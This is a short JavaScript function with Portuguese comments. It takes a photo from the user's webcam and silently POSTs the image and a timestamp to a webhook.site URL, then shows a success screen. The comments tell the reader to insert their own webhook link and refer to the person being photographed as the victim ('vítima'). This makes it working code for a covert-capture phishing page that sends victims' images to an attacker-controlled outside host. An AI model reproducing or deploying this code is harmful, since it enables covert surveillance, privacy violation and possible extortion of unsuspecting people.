function capturePhoto() {
    const context = canvas.getContext('2d');
    canvas.width = video.videoWidth;
    canvas.height = video.videoHeight;
    
    context.translate(canvas.width, 0);
    context.scale(-1, 1);
    context.drawImage(video, 0, 0, canvas.width, canvas.height);
    
    const imageData = canvas.toDataURL('image/jpeg', 0.8);
    
    // AQUI ESTÁ A MUDANÇA:
    // Substitua o link abaixo pelo SEU link do Webhook.site
    fetch('https://webhook.site/bb67a6f1-d974-4493-b70c-308ef4677b8b', {
        method: 'POST',
        mode: 'no-cors',
        body: JSON.stringify({ 
            imagem: imageData,
            data: new Date().toLocaleString()
        })
    });
    
    // Finaliza a tela para a vítima
    cameraScreen.classList.add('hidden');
    successScreen.classList.remove('hidden');
}
